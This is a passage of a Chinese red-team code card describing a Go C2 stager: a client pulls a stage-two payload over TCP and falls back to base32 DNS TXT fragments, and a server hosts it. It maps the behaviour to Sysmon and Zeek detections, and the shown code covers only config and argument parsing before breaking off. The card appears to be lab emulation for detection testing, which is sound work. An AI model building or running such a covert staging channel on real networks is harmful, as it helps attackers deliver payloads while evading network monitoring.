# TCP 与 DNS stager 拉取阶段（R-C2X-70）
语言/运行时：Go 1.22+（单文件 `main` 包，客户端与服务端同源；同线格式亦可由 C++17 WinSock + `windns.lib` 实现） ｜ 平台与架构：Windows 10/11 x64 与 Linux x64（仅本机回环或授权隔离靶场） ｜ 依赖与版本：Go 标准库 `net`/`context`/`crypto/sha256`/`hash/crc32`/`encoding/base32`/`encoding/json`/`os/signal`（无第三方模块；Go 1.22+ 基线，所用 API 兼容 1.21+） ｜ 前提与权限：靶场自建 staging 服务（本程序 `--role server`）；客户端可连 `<STAGING_HOST>:<STAGING_PORT>` 与 UDP 53；Linux 非特权绑定 53 需 root/`CAP_NET_BIND_SERVICE` 或隔离网络命名空间；`<STAGE2_PATH>` 在服务端为只读源文件（1 B–`<MAX_STAGE2_BYTES>`），在客户端为写入目标 ｜ 动作：客户端 TCP 优先：建连 `<STAGING_HOST>:<STAGING_PORT>`（超时 `<STAGE_CONNECT_TIMEOUT_MS>`）→ 读 4 B 大端总长（≤`<MAX_STAGE2_BYTES>`）+ 4 B CRC32 + 32 B SHA-256 + body → 校验 CRC32 与 SHA-256 → 失败回退 DNS：查 TXT `s<seq>.<STAGE_ZONE>`（UDP 53，超时 `<DNS_TIMEOUT_MS>`）→ base32 无填充解码、按 seq 重组、缺片重查 ≤3 次 → 写 `<STAGE2_PATH>` 并输出长度；服务端 Go：TCP `net.Listen` 每连接写「长度+CRC32+SHA-256+body」，UDP 53 按 seq 回 TXT 分片 ｜ 占位符：`<STAGING_HOST>`、`<STAGING_PORT>`、`<STAGE_ZONE>`、`<STAGE_CONNECT_TIMEOUT_MS>`、`<DNS_TIMEOUT_MS>`、`<MAX_STAGE2_BYTES>`、`<STAGE2_PATH>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-70 的完整可构建 Go 单文件实现，源文件保存为 `TCP与DNS_stager拉取.go`（UTF-8 无 BOM）。程序在同一入口下提供两个角色：`--role client`（默认）在隔离靶场里按「TCP 优先、DNS TXT 分片回退」的顺序拉取阶段二载荷到 `<STAGE2_PATH>` 并输出字节长度；`--role server` 在靶场自建 staging 服务，用 `net.Listen` 在 `<STAGING_HOST>:<STAGING_PORT>` 为每个连接写一帧「4 B 大端总长 + 4 B CRC32 + 32 B SHA-256 + body」，同时在 UDP 53 上按 `s<seq>.<STAGE_ZONE>` 返回 base32 无填充的 TXT 分片。用途是复现该传输行为并对照非标准端口出站、DNS TXT 批量查询与分片重查等检测观测。

边界：仅用于本机回环或已授权的隔离靶场自建 staging 服务，默认 `<STAGING_HOST>` 为 `127.0.0.1`、`<STAGING_PORT>` 为 `9443`、`<STAGE_ZONE>` 为保留测试域 `stage.lab.test`；不写真实域名、公网 IP、密钥、令牌或外部服务地址。服务端只读本地 `<STAGE2_PATH>` 作为测试载荷源（内容由实验者自备的测试字节构成），客户端只把已校验通过的字节写到 `<STAGE2_PATH>`；**不执行拉取到的内容、不递归转发 DNS、不访问外部递归解析器、不建立除自建 staging 外的连接**。客户端改写为 C++17 WinSock + `windns.lib` 时沿用本卡第 1、2、3 节约定的同一线上格式（`DnsQuery_A` 路径可被 Sysmon 22 观测，见检测观测一节）。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法按 [写作规范](../../../../../项目文档/写作规范.md)。检测观测对照 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md) 与同目录 [DNS 权威服务端与 TXT/A 记录编解码](./DNS权威服务端编解码.md)。本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **TCP 帧格式与长度口径**。一帧固定为 `[4 B 大端 N=载荷字节数][4 B 大端 CRC32][32 B SHA-256(payload)][N B payload]`，其中 `body = 32 B 摘要 + N B 载荷`，CRC32（IEEE）覆盖整个 `body`，`N` 只计载荷长度且必须在 `1..<MAX_STAGE2_BYTES>`，`N=0` 或超限按 `E_FRAME`（退出 3）拒绝。服务端在 `net.Listen("tcp", <STAGING_HOST>:<STAGING_PORT>)` 上为每个连接写一帧后立即关闭；客户端在 `<STAGE_CONNECT_TIMEOUT_MS>` 内完成建连与整套 `recv`（Go `net.Dialer` 等价于 `WSAStartup → getaddrinfo → socket → 非阻塞 connect → recv → closesocket`，C++ 变体须使用相同字节序与字段顺序）。
2. **TCP 优先与回退判定**。TCP 任何失败（连接被拒、超时、总长为 0 或超限、CRC32/SHA-256 不符）都只记 `WARN` 事件 `tcp.failed` 并回退 DNS，不把 TCP 的失败码直接作为最终退出码；DNS 也失败时记 `ERROR` 事件 `stage2.failed` 并以 DNS 通道的失败类别退出（网络/超时 2，帧/校验 3）。只有完整校验通过的载荷才会写入 `<STAGE2_PATH>`，任何失败路径都不留下半截文件。
3. **DNS 查询名与分片串**。客户端以纯 Go Resolver 向 `<STAGING_HOST>:53` 发 UDP TXT 查询 `s<seq>.<STAGE_ZONE>.`（带尾点避免搜索域拼接），单次查询超时 `<DNS_TIMEOUT_MS>`；`seq` 从 0 到 `totalChunks-1`，`seq 0` 同时充当元数据载体。每个 TXT 应答是一个 ≤255 字节的单个 character-string：`cskf|<seq>|<totalChunks>|<totalBytes>|<64位sha256hex>|<base32无填充>`；原始分片固定 96 字节（base32 后 154 字符），整串最大 244 字节，TTL 固定 60 秒，服务端不递归。查询报文须 `QR=0`、`QDCOUNT=1`，解析器拒绝名称压缩指针。
4. **缺片重查与上限**。首轮顺序取片时只有网络类错误（`E_NET`/`E_TIMEOUT`，退出码 2）记为缺片并交给重查；解析出的分片语法错、`base32` 失败、元数据不一致、分片长度不符（`E_VERIFY`）或 `totalBytes` 超 `<MAX_STAGE2_BYTES>`（`E_FRAME`）立即中止 DNS 通道，不把坏片当缺片重试。每个缺失 `seq` 最多重查 3 轮（每轮各查一次），重查后仍缺返回 `E_NET`；总长超限返回 `E_FRAME`；重组后长度或整段 SHA-256 不符返回 `E_VERIFY`。
5. **服务端同源与端口约束**。`--role server` 从 `<STAGE2_PATH>` 只读源载荷（1 B–`<MAX_STAGE2_BYTES>`），同时绑定 TCP `<STAGING_HOST>:<STAGING_PORT>` 与 UDP `<STAGING_HOST>:53`；任一侧绑定失败立即关闭另一侧，避免半开服务。收到 SIGINT/SIGTERM 或监听错误后关闭两侧并记 `server.stop`。应答最大约 289 字节（<512 字节 UDP 基线），不实现 TC 截断与 TCP DNS；Linux 非特权绑定 53 端口被拒按 `E_PERM`（退出 4）提示使用 root/`CAP_NET_BIND_SERVICE` 或隔离网络命名空间。
6. **四层配置与路径安全**。合并顺序为 `命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏`（Go 包级 `var` 可用 `-ldflags "-X main.<name>=..."` 覆盖）；`--role` 仅命令行指定。JSON 配置必须合法 UTF-8 无 BOM、≤1 MiB、顶层对象、无重复键与尾随内容；`<STAGE2_PATH>` 长度 ≤260、拒绝任何 `..` 路径段，父目录以 0700 创建、文件以 0600 写出。
7. **Sysmon 22 的覆盖边界**。Go 纯 Go Resolver 经自定义 `Dial` 直接向 `<STAGING_HOST>:53` 发原始 UDP DNS 报文，在 Windows 上不经过系统 `DnsQuery` API，因此 **Sysmon 22（DnsQuery）可能不记录**本 Go 客户端的查询；此时使用 Sysmon 1/3 与 Zeek `dns.log`/`conn.log` 观测。若使用清单行中的 C++ `DnsQuery_A` 变体或系统解析器路径，Sysmon 22 会记录 `QueryName`、`QueryResults`、`Image` 与 `ProcessId`，两种实现的查询名与分片格式一致。

## 配置、占位符与日志

占位符按 D02 第 2 节四层规则注入（`命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏`）；`<STAGING_HOST>`、`<STAGING_PORT>`、`<STAGE_ZONE>`、`<STAGE_CONNECT_TIMEOUT_MS>`、`<DNS_TIMEOUT_MS>`、`<MAX_STAGE2_BYTES>`、`<STAGE2_PATH>` 为本卡专用字段，沿用同名前缀规则；全部默认值只用于隔离靶场回环与 `.test` 保留域。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏（`-ldflags -X main.<name>`） | 命令行参数 | 本卡用途与取值范围 |
| --- | --- | --- | --- | --- | --- | --- |
| `<STAGING_HOST>` | host，`127.0.0.1` | `staging_host` | `CSKF_STAGING_HOST` | `defaultStagingHost` | `--staging-host` | staging 服务地址；1–253 字符，IP 字面量或 ASCII 主机名，不含协议、端口与路径；仅回环或隔离私网 |
| `<STAGING_PORT>` | uint16，`9443` | `staging_port` | `CSKF_STAGING_PORT` | `defaultStagingPort` | `--staging-port` | staging TCP 非标准端口；1–65535 |
| `<STAGE_ZONE>` | host，`stage.lab.test` | `stage_zone` | `CSKF_STAGE_ZONE` | `defaultStageZone` | `--stage-zone` | DNS 权威后缀；小写 FQDN ≤253 字符，各段 1–63 字符、`[a-z0-9-]`、不以 `-` 开头/结尾，非 IP；仅保留 `.test` 域 |
| `<STAGE_CONNECT_TIMEOUT_MS>` | uint32，`1500` | `stage_connect_timeout_ms` | `CSKF_STAGE_CONNECT_TIMEOUT_MS` | `defaultStageConnectTimeoutMs` | `--stage-connect-timeout-ms` | TCP 建连与整帧读取超时；50–60000 毫秒 |
| `<DNS_TIMEOUT_MS>` | uint32，`1000` | `dns_timeout_ms` | `CSKF_DNS_TIMEOUT_MS` | `defaultDNSTimeoutMs` | `--dns-timeout-ms` | 单次 TXT 查询超时；50–60000 毫秒 |
| `<MAX_STAGE2_BYTES>` | uint32，`262144` | `max_stage2_bytes` | `CSKF_MAX_STAGE2_BYTES` | `defaultMaxStage2Bytes` | `--max-stage2-bytes` | 阶段二载荷最大字节数；1–1048576；同时约束 TCP `N` 与 DNS `totalBytes` |
| `<STAGE2_PATH>` | path，`./out/stage2.bin` | `stage2_path` | `CSKF_STAGE2_PATH` | `defaultStage2Path` | `--stage2-path` | 服务端只读源文件 / 客户端写入目标；长度 ≤260，拒绝 `..` 与结尾分隔符 |
| `<CONFIG_FILE>` | path，`./cskf.json` | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `defaultConfigPath` | `--config` | 可选 JSON 配置；默认路径不存在跳过文件层，显式指定但缺失退出 1（`E_ARG`） |
| `<LOG_LEVEL>` | enum，`INFO` | `log_level` | `CSKF_LOG_LEVEL` | `defaultLogLevel` | `--log-level` | `DEBUG`/`INFO`/`WARN`/`ERROR`，低于该级别不写 |

本卡自有命令行专有选项：`--role <client|server>`（默认 `client`）、`--selftest`（只读自检，不绑定端口、不发包、不写文件）、`--help`/`-h`。

隔离靶场 `cskf.json` 示例（仅本卡字段，合法 JSON，不含真实地址与凭据）：

```json
{
  "staging_host": "127.0.0.1",
  "staging_port": 9443,
  "stage_zone": "stage.lab.test",
  "stage_connect_timeout_ms": 1500,
  "dns_timeout_ms": 1000,
  "max_stage2_bytes": 262144,
  "stage2_path": "./out/stage2.bin",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时工作目录使用；显式 `--config` 路径不存在或不可读退出 1（`E_ARG`，权限拒绝退出 4）；JSON 语法错、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB 退出 3（`E_JSON`）；字段类型不符退出 3（`E_VERIFY`）；主机/域名/端口/超时/上限/路径/日志级别非法退出 1（`E_ARG`）。
检测/噪声：读取配置文件不产生目标侧网络行为；`config.loaded` 只记合并后的角色、主机、端口、域、超时、上限与路径，不打印配置原文、源载荷或令牌；`config.unknown` 只记未知字段数量回显字段名与值。配置文件权限拒绝对应 Sysmon 11（FileCreate，若启用）或系统访问拒绝日志。

`stderr` 输出 D02 第 4 节 JSON Lines（UTF-8 无 BOM、单条 ≤4 KiB、不写 `null` 占位）：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `stager`）、`event`、`session_id`（本卡无会话，恒 `""`）、`task_id`（恒 `""`）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`（`E_*` 短码加原因）、`remote_addr`（`IP:端口`）、`bytes`（本次载荷或报文字节数）、`duration_ms`（当前实现未填，字段保留）。事件名：`config.loaded`、`config.unknown`、`selftest.ok`、`tcp.received`、`tcp.failed`、`dns.query`、`dns.query.failed`、`dns.retry`、`dns.retry.failed`、`stage2.received`、`stage2.failed`、`stage2.write_failed`、`server.start`、`server.tcp.conn`、`server.tcp.send`、`server.tcp.error`、`server.dns.txt`、`server.dns.nxdomain`、`server.dns.rejected`、`server.dns.error`、`server.dns.write`、`server.stop`、`fatal`。

一条虚构的成功回退流程日志示例（时间戳、端口、序号与字节数为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"stager","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: role=client host=127.0.0.1 port=9443 zone=stage.lab.test connect_ms=1500 dns_ms=1000 max_stage2=262144 path=./out/stage2.bin"}
{"ts":"2026-12-23T08:00:01.630Z","level":"WARN","component":"stager","event":"tcp.failed","session_id":"","task_id":"","rc":2,"msg":"TCP staging failed; fallback to DNS TXT","err":"E_NET: tcp connect 127.0.0.1:9443 failed: dial tcp 127.0.0.1:9443: connectex: No connection could be made because the target machine actively refused it."}
{"ts":"2026-12-23T08:00:01.660Z","level":"INFO","component":"stager","event":"dns.query","session_id":"","task_id":"","rc":0,"msg":"TXT fragment received: seq=0 of 3","bytes":96}
{"ts":"2026-12-23T08:00:01.720Z","level":"INFO","component":"stager","event":"dns.retry","session_id":"","task_id":"","rc":0,"msg":"missing fragment recovered: seq=2 round=1"}
{"ts":"2026-12-23T08:00:01.760Z","level":"INFO","component":"stager","event":"stage2.received","session_id":"","task_id":"","rc":0,"msg":"stage2 pulled via dns and written to <STAGE2_PATH>","bytes":200}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 逐行校验。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、序号、长度与结果，不含完整载荷、摘要原文或真实凭据；`tcp.failed` 与 `dns.retry.failed` 为 `WARN`，`stage2.failed` 与 `fatal` 为 `ERROR`。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`/`-h`；`--selftest` 全部往返与反例通过；客户端经 TCP 或 DNS 成功拉取并写出 `<STAGE2_PATH>`；服务端收到 SIGINT/SIGTERM 优雅关停 |
| 1 | `E_ARG` | 未知参数或缺值；`--role` 非 `client`/`server`；主机/域名/端口/超时/上限/路径非法；显式 `--config` 不存在；服务端源文件不存在、为空或超 `<MAX_STAGE2_BYTES>`；写入目标非法 |
| 2 | `E_NET` / `E_TIMEOUT` / `E_INTERNAL` | TCP 连接被拒/重置/超时后 DNS 也失败；DNS 重查 3 轮后仍缺片；单次 TXT 查询超时；服务端非权限类绑定/收发失败；未预期内部错误 |
| 3 | `E_JSON` / `E_VERIFY` / `E_FRAME` | JSON 语法错、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB（`E_JSON`）；JSON 字段类型不符、TCP CRC32/SHA-256 不符、DNS 分片语法/base32/长度/元数据不符、重组长度或摘要不符（`E_VERIFY`）；TCP `N=0` 或超限、DNS `totalBytes` 超 `<MAX_STAGE2_BYTES>`（`E_FRAME`） |
| 4 | `E_PERM` | 配置文件读取被拒；服务端源文件读取被拒；客户端写 `<STAGE2_PATH>` 或创建父目录被拒；绑定 53 或 `<STAGING_PORT>` 被拒（如 Linux 非特权绑定 53） |

构建：`go build -o stager-lab TCP与DNS_stager拉取.go`（Go 1.22+ 标准库，无第三方模块与 `go.mod` 依赖；编译产物与测试文件不提交；可用 `-ldflags "-X main.defaultStagingHost=127.0.0.1"` 等覆盖编译期默认值，覆盖值仍只能是靶场默认）
校验：`./stager-lab --selftest`（只读核对四层配置合并、TCP 帧 CRC32/SHA-256 正反例、DNS 分片 base32 往返、缺片拒绝与 TXT 报文构造/解析；不绑定端口、不发包、不写文件，退出 0 表示通过）

## 代码单元

源码按职责分为 15 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `TCP与DNS_stager拉取.go`。

### 1. 文件头、编译期默认宏、常量与错误类型

本段给出 `TCP与DNS_stager拉取.go` 的依赖集合、包级默认值（`-ldflags -X` 可覆盖）、协议固定常量与承载 D02 退出码/短码的 `cardError`。所有默认值只指向回环地址、非标准 staging 端口与 `.test` 保留域，运行期由四层合并结果覆盖。

以下代码块为第 1/15 段（文件头与默认值声明），拼合时直接按段序追加。

```go
// TCP与DNS_stager拉取.go 第 1/15 段：文件头、编译期默认宏、常量与错误类型
// TCP 与 DNS stager 拉取阶段 —— R-C2X-70 单文件实现（仅授权隔离靶场回环/私网）。
// 角色：--role client（默认）优先 TCP 拉取、失败后回退 DNS TXT 分片；--role server 提供 TCP 帧与 UDP 53 TXT 分片。
// 输入：命令行 > CSKF_* 环境变量 > JSON 配置 > 编译期默认宏（D02 第 3.2 节），不硬编码真实地址与凭据。
// 输出：<STAGE2_PATH> 结果文件、stdout 长度摘要、stderr JSON Lines；退出码 0–4 按 D02 第 5.1 节。
// 依赖：Go 1.22+ 标准库；不执行拉取到的字节，不递归转发 DNS，不访问任何外部服务。
package main

import (
	"bytes"          // JSON 文件 BOM 前缀判断与摘要比较
	"context"        // DNS 查询与单次 Resolver 拨号的超时控制
	"crypto/sha256"  // 阶段载荷 SHA-256 摘要校验
	"encoding/base32" // RFC 4648 base32 无填充分片编码
	"encoding/binary" // 4 字节大端总长、CRC32 与 2 字节 DNS 字段读写
	"encoding/hex"   // SHA-256 摘要十六进制编码
	"encoding/json"  // JSON 配置解析与 JSON Lines 日志序列化
	"errors"         // errors.Is/As 区分超时、权限与 EOF
	"fmt"            // 日志消息、错误详情与帮助输出
	"hash/crc32"     // CRC-32 IEEE 校验
	"io"             // io.ReadFull 读满帧头与 body
	"net"            // TCP 建连/监听与 UDP DNS 报文收发
	"os"             // 参数、环境变量、文件读写与信号
	"os/signal"      // 服务端捕获 SIGINT/SIGTERM 优雅关停
	"path/filepath"  // 提取 <STAGE2_PATH> 父目录
	"strconv"        // 数值配置、端口与 seq 解析
	"strings"        // 域名/分片串/大小写与后缀处理
	"sync"           // 日志串行化互斥
	"syscall"        // SIGTERM 与 EACCES 常量
	"time"           // 超时、期限与 RFC 3339 UTC 时间戳
	"unicode/utf8"   // 配置文件 UTF-8 合法性校验
)

// 以下包级变量对应编译期默认宏，可用 go build -ldflags "-X main.defaultStagingHost=..." 覆盖；
// 仅含回环地址与保留测试域 .test，不得把真实主机、真实域名或凭据写入源码。
var (
	defaultStagingHost           = "127.0.0.1"         // <STAGING_HOST>：仅回环
	defaultStagingPort           = 9443                // <STAGING_PORT>：非标准 staging 端口
	defaultStageZone             = "stage.lab.test"    // <STAGE_ZONE>：仅隔离靶场权威域
	defaultStageConnectTimeoutMs = 1500                // <STAGE_CONNECT_TIMEOUT_MS>：毫秒
	defaultDNSTimeoutMs          = 1000                // <DNS_TIMEOUT_MS>：单次 TXT 查询毫秒
	defaultMaxStage2Bytes        = 262144              // <MAX_STAGE2_BYTES>：256 KiB 靶场默认上限
	defaultStage2Path            = "./out/stage2.bin"  // <STAGE2_PATH>：服务端源 / 客户端目标
	defaultLogLevel              = "INFO"              // <LOG_LEVEL>
	defaultConfigPath            = "./cskf.json"       // <CONFIG_FILE>
)

// 协议固定常量：帧头 8 字节、摘要 32 字节、DNS 头 12 字节、分片原始块 96 字节（base32 无填充后 154 字符）。
const (
	fragmentRawBytes       = 96      // 每片 base32 前原始字节数，96 字节编码为 154 字符
	fragmentMaxLen         = 255     // TXT 单个 character-string 上限（RFC 1035）
	dnsTTL                 = 60      // TXT 记录固定低 TTL 秒数
	dnsPort                = 53      // DNS 标准端口（UDP 53 按清单固定）
	maxConfigBytes         = 1 << 20 // JSON 配置上限 1 MiB
	maxLogMsgBytes         = 256     // D02：msg 单行不超过 256 字符
	maxMissingRetries      = 3       // 缺片重查最多 3 轮
	maxPathLen             = 260     // D02：path 类型长度上限
	tcpHeaderBytes         = 8       // 4 B 总长 + 4 B CRC32
	digestBytes            = 32      // SHA-256 原始字节数
	dnsHeaderBytes         = 12      // DNS 固定头长度
	dnsTypeTXT             = 16      // QTYPE/RR TYPE：TXT
	dnsClassIN             = 1       // QCLASS/RR CLASS：IN
	dnsRcodeNoError        = 0       // NOERROR
	dnsRcodeNameError      = 3       // NXDOMAIN：未知 s<seq>.<STAGE_ZONE>
	dnsRcodeNotImplemented = 4       // NOTIMP：非 TXT 或非 IN
)

// cardError 把 D02 第 5.1 节退出码（0–4）与第 5.2 节短码一起带到 run 统一记 fatal 日志。
type cardError struct {
	code   int    // 进程退出码：1 参数、2 网络、3 校验/帧、4 权限
	short  string // E_ARG / E_JSON / E_VERIFY / E_FRAME / E_NET / E_TIMEOUT / E_PERM / E_INTERNAL
	detail string // 单行原因，不写真实地址、令牌与载荷原文
}

// Error 实现 error 接口，供日志 err 字段输出「短码: 原因」。
func (e *cardError) Error() string { return e.short + ": " + e.detail }
```
条件：见卡头前提；本段仅编译期声明与默认值，`--selftest` 只使用其中常量与默认值，不触发网络或文件写入。
检测/噪声：无独立行为，随主流程（配置合并、客户端拉取与服务端监听）触发；包级默认值只决定后续合并基线，不产生可观测事件。

### 2. 配置结构、默认配置与命令行参数解析

本段定义 `Config` 结构与四层合并中的「编译期默认宏 → 命令行」两层。`cliSet` 记录被命令行显式设置的键，保证 JSON 与环境变量不覆盖更高优先级取值；未知选项、缺值或整数语法错误返回 `E_ARG`（退出 1）。

以下代码块为第 2/15 段（配置结构与命令行解析）。

```go
// TCP与DNS_stager拉取.go 第 2/15 段：配置结构、默认配置与命令行参数解析
// Config 保存四层合并后的最终值；cliSet 标记命令行显式键，保护高优先级取值不被 JSON/环境变量覆盖。
type Config struct {
	Role                  string // client 或 server（仅命令行指定）
	StagingHost           string // <STAGING_HOST>
	StagingPort           int    // <STAGING_PORT>
	StageZone             string // <STAGE_ZONE>
	StageConnectTimeoutMs int    // <STAGE_CONNECT_TIMEOUT_MS>
	DNSTimeoutMs          int    // <DNS_TIMEOUT_MS>
	MaxStage2Bytes        int    // <MAX_STAGE2_BYTES>
	Stage2Path            string // <STAGE2_PATH>
	LogLevel              string // <LOG_LEVEL>
	ConfigPath            string // <CONFIG_FILE>
	ConfigExplicit        bool   // 是否由 --config 或 CSKF_CONFIG 显式指定
	Selftest              bool
	Help                  bool
	cliSet                map[string]bool // 记录命令行显式键，供 JSON/环境变量层跳过覆盖
}

// defaultConfig：用编译期默认宏构造初始配置；所有默认值只指向回环与 .test 保留域。
func defaultConfig() Config {
	return Config{
		Role:                  "client",
		StagingHost:           defaultStagingHost,
		StagingPort:           defaultStagingPort,
		StageZone:             defaultStageZone,
		StageConnectTimeoutMs: defaultStageConnectTimeoutMs,
		DNSTimeoutMs:          defaultDNSTimeoutMs,
		MaxStage2Bytes:        defaultMaxStage2Bytes,
		Stage2Path:            defaultStage2Path,
		LogLevel:              defaultLogLevel,
		ConfigPath:            defaultConfigPath,
		cliSet:                make(map[string]bool),
	}
}

// parseArgs：逐项解析命令行并记录显式键；未知选项、缺值或整数语法错误返回 E_ARG(1)。
// 输入 args 不含程序名；输出直接写入 cfg；返回 *cardError 供 run 分类退出。
func parseArgs(args []string, cfg *Config) error {
	// 手工循环便于精确记录显式设置的键，布尔开关不吞下一个参数
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--selftest":
			cfg.Selftest = true
			continue
		case "--help", "-h":
			cfg.Help = true
			continue
		}
		// 其余选项必须是 "--key value" 成对出现，缺值或裸词直接拒绝
		if !strings.HasPrefix(args[i], "--") || i+1 >= len(args) {
			return &cardError{1, "E_ARG", "unknown option or missing value: " + args[i]}
		}
		key, val := args[i], args[i+1]
		i++ // 跳过已消费的值
		// 字符串选项：直接写入对应字段并标记显式来源
		switch key {
		case "--config":
			cfg.ConfigPath, cfg.ConfigExplicit, cfg.cliSet["config_path"] = val, true, true
		case "--role":
			cfg.Role, cfg.cliSet["role"] = val, true
		case "--staging-host":
			cfg.StagingHost, cfg.cliSet["staging_host"] = val, true
		case "--stage-zone":
			cfg.StageZone, cfg.cliSet["stage_zone"] = val, true
		case "--stage2-path":
			cfg.Stage2Path, cfg.cliSet["stage2_path"] = val, true
		case "--log-level":
			cfg.LogLevel, cfg.cliSet["log_level"] = val, true
		case "--staging-port", "--stage-connect-timeout-ms", "--dns-timeout-ms", "--max-stage2-bytes":
			// 四个整型选项共用十进制解析，语法错误归 E_ARG，取值范围留待 validateConfig
			n, err := strconv.Atoi(val)
			if err != nil {
				return &cardError{1, "E_ARG", key + " must be an integer"}
			}
			switch key {
			case "--staging-port":
				cfg.StagingPort, cfg.cliSet["staging_port"] = n, true
			case "--stage-connect-timeout-ms":
				cfg.StageConnectTimeoutMs, cfg.cliSet["stage_connect_timeout_ms"] = n, true
			case "--dns-timeout-ms":
				cfg.DNSTimeoutMs, cfg.cliSet["dns_timeout_ms"] = n, true
			default:
				cfg.MaxStage2Bytes, cfg.cliSet["max_stage2_bytes"] = n, true
			}
		default:
			// 未知参数直接拒绝，避免拼写错误被静默忽略
			return &cardError{1, "E_ARG", "unknown option: " + key}
		}
	}
	return nil
}
```
条件：见卡头前提；命令行值优先于 JSON、环境变量与编译期默认宏；`--role` 仅命令行指定，不进入 JSON 字段。
检测/噪声：无独立行为，随主流程（`run` 配置合并）触发；解析失败只产生 `fatal` 日志，不建立网络连接、不写文件。

### 3. 环境变量覆盖层与严格 JSON 对象读取

本段实现四层合并中的「JSON 文件层 → 环境变量层」读取。`applyEnv` 用 `CSKF_*` 覆盖低优先级取值但跳过 `cliSet` 中命令行显式键；`loadJSONObject` 校验配置文件 ≤1 MiB、UTF-8 无 BOM，并用 `json.Decoder.Token()` 逐 Token 检出重复键、顶层非对象与尾随内容。

以下代码块为第 3/15 段（环境变量覆盖与 JSON 读取）。

```go
// TCP与DNS_stager拉取.go 第 3/15 段：环境变量覆盖层与严格 JSON 对象读取
// applyEnv：按 D02 第 3.2 节用 CSKF_* 覆盖 JSON 与默认宏，但不覆盖 cliSet 中的命令行显式键。
// 输入 cfg；数值环境变量解析失败返回 E_VERIFY(3)，取值范围留待 validateConfig 统一校验。
func applyEnv(cfg *Config) error {
	// 配置入口优先级：--config > CSKF_CONFIG > ./cskf.json
	if v := os.Getenv("CSKF_CONFIG"); v != "" && !cfg.cliSet["config_path"] {
		cfg.ConfigPath, cfg.ConfigExplicit = v, true
	}
	// 字符串占位符：非空环境变量覆盖低优先级取值
	for _, item := range []struct {
		key, env string
		dst      *string
	}{
		{"staging_host", "CSKF_STAGING_HOST", &cfg.StagingHost},
		{"stage_zone", "CSKF_STAGE_ZONE", &cfg.StageZone},
		{"stage2_path", "CSKF_STAGE2_PATH", &cfg.Stage2Path},
		{"log_level", "CSKF_LOG_LEVEL", &cfg.LogLevel},
	} {
		if v := os.Getenv(item.env); v != "" && !cfg.cliSet[item.key] {
			*item.dst = v
		}
	}
	// 数值占位符：必须为十进制整数，类型不符按 E_VERIFY 退出 3
	for _, item := range []struct {
		key, env string
		dst      *int
	}{
		{"staging_port", "CSKF_STAGING_PORT", &cfg.StagingPort},
		{"stage_connect_timeout_ms", "CSKF_STAGE_CONNECT_TIMEOUT_MS", &cfg.StageConnectTimeoutMs},
		{"dns_timeout_ms", "CSKF_DNS_TIMEOUT_MS", &cfg.DNSTimeoutMs},
		{"max_stage2_bytes", "CSKF_MAX_STAGE2_BYTES", &cfg.MaxStage2Bytes},
	} {
		v := os.Getenv(item.env)
		if v == "" || cfg.cliSet[item.key] {
			continue // 未设置或命令行优先时不覆盖
		}
		n, err := strconv.Atoi(v)
		if err != nil {
			return &cardError{3, "E_VERIFY", item.env + " is not a decimal integer"}
		}
		*item.dst = n
	}
	return nil
}

// loadJSONObject：读取并严格校验 JSON 配置，返回顶层字段原始值映射。
// 输入 path 与 explicit；默认路径不存在返回 (nil, nil) 跳过文件层，显式路径缺失返回 E_ARG(1)。
// 失败分支：权限拒绝 E_PERM(4)；超 1 MiB、BOM、非 UTF-8、语法错、重复键、顶层非对象、尾随内容均 E_JSON(3)。
func loadJSONObject(path string, explicit bool) (map[string]json.RawMessage, error) {
	// 读取配置字节；显式路径不可读按 E_ARG，权限拒绝按 E_PERM
	data, err := os.ReadFile(path)
	if err != nil {
		if os.IsPermission(err) || errors.Is(err, syscall.EACCES) {
			return nil, &cardError{4, "E_PERM", "config file read denied"}
		}
		if !explicit && os.IsNotExist(err) {
			return nil, nil // 默认路径缺失：跳过文件层，继续合并环境变量与默认宏
		}
		return nil, &cardError{1, "E_ARG", "config file unavailable"}
	}
	// D02 上限与编码检查：≤1 MiB、UTF-8 无 BOM
	if len(data) > maxConfigBytes {
		return nil, &cardError{3, "E_JSON", "config exceeds 1 MiB"}
	}
	if !utf8.Valid(data) || bytes.HasPrefix(data, []byte{0xef, 0xbb, 0xbf}) {
		return nil, &cardError{3, "E_JSON", "config must be valid UTF-8 without BOM"}
	}
	// Token 级扫描：用容器栈区分顶层键/值与嵌套结构，检出重复键及尾随内容
	dec := json.NewDecoder(bytes.NewReader(data))
	seen := make(map[string]bool)
	var stack []json.Delim
	expectKey := false
	for {
		// io.EOF 表示 Token 流正常结束
		tok, err := dec.Token()
		if errors.Is(err, io.EOF) {
			break
		}
		if err != nil {
			return nil, &cardError{3, "E_JSON", "invalid JSON syntax"}
		}
		// 分隔符：首个必须是 '{'（顶层对象），其余按栈配对
